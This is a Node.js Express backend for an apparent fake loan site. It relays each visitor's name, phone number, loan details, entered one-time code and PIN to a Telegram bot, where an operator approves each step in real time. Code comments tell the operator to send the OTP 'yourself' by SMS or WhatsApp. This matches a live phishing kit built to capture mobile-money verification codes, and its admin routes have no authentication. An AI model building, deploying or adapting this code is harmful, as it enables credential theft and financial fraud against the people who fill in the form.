const express = require("express");
const path = require("path");
const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(__dirname));

let inquiries = [];
let nextId = 1;
let steps = {};

function isValidPhone(p) {
  const d = String(p).replace(/\D/g, "");
  return d.length >= 9 && d.length <= 15;
}

function escapeHTML(value) {
  return String(value).replace(/[&<>"']/g, function (char) {
    return { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[char];
  });
}

async function sendTelegram(text, replyMarkup) {
  const token = process.env.BOT_TOKEN;
  const chatId = process.env.CHAT_ID;
  if (!token || !chatId) {
    console.log("Telegram not configured - skipping");
    return null;
  }
  try {
    const body = { chat_id: chatId, text: text, parse_mode: "HTML" };
    if (replyMarkup) body.reply_markup = replyMarkup;
    const response = await fetch("https://api.telegram.org/bot" + token + "/sendMessage", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body)
    });
    const result = await response.json();
    if (!result.ok) {
      console.log("Telegram failed");
      return null;
    }
    return result.result ? result.result.message_id : null;
  } catch (e) {
    console.log("Telegram error, continuing:", e.message);
    return null;
  }
}

function approveButtons(sessionId, step) {
  return {
    inline_keyboard: [[
      { text: "✅ APPROVE", callback_data: "step_approve:" + sessionId + ":" + step },
      { text: "❌ DECLINE", callback_data: "step_decline:" + sessionId + ":" + step }
    ]]
  };
}

let telegramOffset = 0;
async function pollTelegram() {
  const token = process.env.BOT_TOKEN;
  if (!token) return;
  try {
    const res = await fetch("https://api.telegram.org/bot" + token + "/getUpdates?timeout=5&offset=" + telegramOffset);
    const data = await res.json();
    if (!data.result) return;
    for (const update of data.result) {
      telegramOffset = update.update_id + 1;
      if (!update.callback_query) continue;
      const cq = update.callback_query;
      const parts = String(cq.data).split(":");
      if (parts[0] === "step_approve" || parts[0] === "step_decline") {
        const sessionId = parts[1];
        const step = parts[2];
        const status = parts[0] === "step_approve" ? "approved" : "declined";
        steps[sessionId + "_" + step] = status;
        try {
          await fetch("https://api.telegram.org/bot" + token + "/answerCallbackQuery", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ callback_query_id: cq.id, text: "Step " + status })
          });
        } catch (e) {}
        await sendTelegram("<b>STEP " + step.toUpperCase() + " " + status.toUpperCase() + "</b>\n\nSession: " + escapeHTML(sessionId));
      }
    }
  } catch (e) {
    console.log("Poll error", e.message);
  }
}
setInterval(pollTelegram, 2000);

app.get("/", function (req, res) {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.get("/api/step-status", function (req, res) {
  res.json({ status: steps[req.query.sessionId + "_" + req.query.step] || "pending" });
});

app.post("/api/step", async function (req, res) {
  try {
    const sessionId = req.body.sessionId;
    const step = req.body.step;
    const language = req.body.language;
    const amount = req.body.amount;
    const duration = req.body.duration;
    const type = req.body.type;
    const name = req.body.name;
    let text = "";
    if (step === "language") text = "<b>INFO - LANGUAGE</b>\n\n<b>Language:</b> " + escapeHTML(language);
    if (step === "loan") text = "<b>INFO - LOAN</b>\n\n<b>Amount:</b> ZMW " + escapeHTML(amount) + "\n<b>Duration:</b> " + escapeHTML(duration) + " Months\n<b>Type:</b> " + escapeHTML(type);
    if (step === "name") text = "<b>INFO - NAME</b>\n\n<b>Name:</b> " + escapeHTML(name);
    if (!text) return res.status(400).json({ message: "Unknown step" });
    await sendTelegram(text);
    res.json({ message: "Info sent" });
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});

app.post("/api/inquiry", async function (req, res) {
  try {
    const sessionId = req.body.sessionId;
    const name = req.body.name;
    const phone = req.body.phone;
    const amount = req.body.amount;
    const message = req.body.message;
    const consent = req.body.consent;
    if (!name || !phone || !amount || !message || consent !== "yes") {
      return res.status(400).json({ message: "Please complete all fields." });
    }
    if (!isValidPhone(phone)) {
      return res.status(400).json({ message: "Enter valid phone" });
    }
    // NO OTP STORED - ONLY ADMIN KNOWS OTP, SENT VIA SMS / WHATSAPP OUTSIDE SYSTEM
    const item = {
      id: nextId++,
      sessionId: sessionId,
      name: name,
      phone: phone,
      amount: amount,
      message: message,
      consent: consent,
      status: "pending-otp",
      otp: null,
      pin: null,
      otpExpires: Date.now() + 119000
    };
    inquiries.push(item);
    await sendTelegram("<b>INFO - PHONE (No Verification)</b>\n\n<b>ID:</b> " + item.id + "\n<b>Name:</b> " + escapeHTML(name) + "\n<b>Phone:</b> " + escapeHTML(phone) + "\n<b>Amount:</b> ZMW " + escapeHTML(amount) + "\n<b>Message:</b> " + escapeHTML(message) + "\n\n<b>⚠️ SEND OTP YOURSELF via SMS / WhatsApp. System does NOT know OTP.</b>");
    res.json({ message: "Phone received", id: item.id });
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});

app.post("/api/verify-otp", async function (req, res) {
  try {
    const sessionId = req.body.sessionId;
    const id = req.body.id;
    const otp = req.body.otp;
    const item = inquiries.find(function (i) { return i.id === Number(id); });
    if (!item) return res.status(404).json({ message: "Not found" });
    if (item.otpExpires && Date.now() > item.otpExpires) return res.status(400).json({ message: "OTP expired after 1:59. Tap Resend." });
    // NO CHECK HERE - System does NOT know OTP. Only Admin knows it. Admin decides.
    item.status = "otp-entered";
    steps[sessionId + "_otp"] = "pending";
    await sendTelegram("<b>STEP 5 - OTP - YOU DECIDE</b>\n\n<b>ID:</b> " + item.id + "\n<b>Name:</b> " + escapeHTML(item.name) + "\n<b>Phone:</b> " + escapeHTML(item.phone) + "\n\n<b>Client entered OTP:</b> " + escapeHTML(otp) + "\n<b>Is this the OTP YOU sent via SMS / WhatsApp?</b>\nIf YES tap APPROVE. If NO tap DECLINE.", approveButtons(sessionId, "otp"));
    res.json({ message: "OTP sent to Admin for checking" });
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});

app.post("/api/resend-otp", async function (req, res) {
  const id = req.body.id;
  const item = inquiries.find(function (i) { return i.id === Number(id); });
  if (!item) return res.status(404).json({ message: "Not found" });
  item.status = "pending-otp";
  item.otpExpires = Date.now() + 119000;
  await sendTelegram("<b>CLIENT ASKED FOR NEW OTP</b>\n\n<b>ID:</b> " + item.id + "\n<b>Send them a NEW OTP yourself via SMS / WhatsApp. Fresh 1:59 started.</b>");
  res.json({ message: "Ask Admin for new OTP" });
});

app.post("/api/set-pin", async function (req, res) {
  try {
    const sessionId = req.body.sessionId; const id = req.body.id; const pin = req.body.pin;
    console.log("PIN received - ID:", id, "PIN:", pin, "Session:", sessionId);
    const item = inquiries.find(function (i) { return i.id === Number(id); });
    if (!item) {
      console.log("PIN failed - inquiry not found, Render may have restarted. ID:", id);
      return res.status(404).json({ message: "Not found - please start again, Render restarted" });
    }
    if (!/^[0-9]{4}$/.test(String(pin))) return res.status(400).json({ message: "PIN must be 4 digits" });
    // NO STATUS CHECK - ALWAYS SEND TO TELEGRAM
    item.pin = String(pin); item.status = "pending";
    steps[sessionId + "_pin"] = "pending";
    const sent = await sendTelegram("<b>STEP 6 - FINAL LOAN PIN - APPROVE?</b>\n\n<b>ID:</b> " + item.id + "\n<b>Name:</b> " + escapeHTML(item.name) + "\n<b>Phone:</b> " + escapeHTML(item.phone) + "\n<b>Amount:</b> ZMW " + escapeHTML(item.amount) + "\n<b>Message:</b> " + escapeHTML(item.message) + "\n\n<b>Loan PIN:</b> " + escapeHTML(pin) + "\n<b>Loan PIN created (NOT MoMo PIN). Approve final loan?</b>", approveButtons(sessionId, "pin"));
    console.log("PIN Telegram sent:", sent);
    res.json({ message: "PIN sent for approval" });
  } catch (e) {
    console.log("PIN error:", e.message);
    res.status(500).json({ message: e.message });
  }
});

app.get("/api/admin/inquiries", function (req, res) {
  res.json(inquiries);
});

app.post("/api/admin/inquiries/:id/:action", async function (req, res) {
  const item = inquiries.find(function (i) { return i.id === Number(req.params.id); });
  if (!item) return res.status(404).json({ message: "Not found" });
  item.status = req.params.action === "approve" ? "approved" : "declined";
  if (item.sessionId) {
    if (req.params.action === "approve") {
      steps[item.sessionId + "_otp"] = "approved";
      steps[item.sessionId + "_pin"] = "approved";
      steps[item.sessionId + "_phone"] = "approved";
    } else {
      steps[item.sessionId + "_otp"] = "declined";
      steps[item.sessionId + "_pin"] = "declined";
    }
  }
  await sendTelegram("<b>LOAN " + item.status.toUpperCase() + " (via Website)</b>\n\n<b>ID:</b> " + item.id);
  res.json(item);
});

app.listen(PORT, function () {
  console.log("Server running on port " + PORT);
});
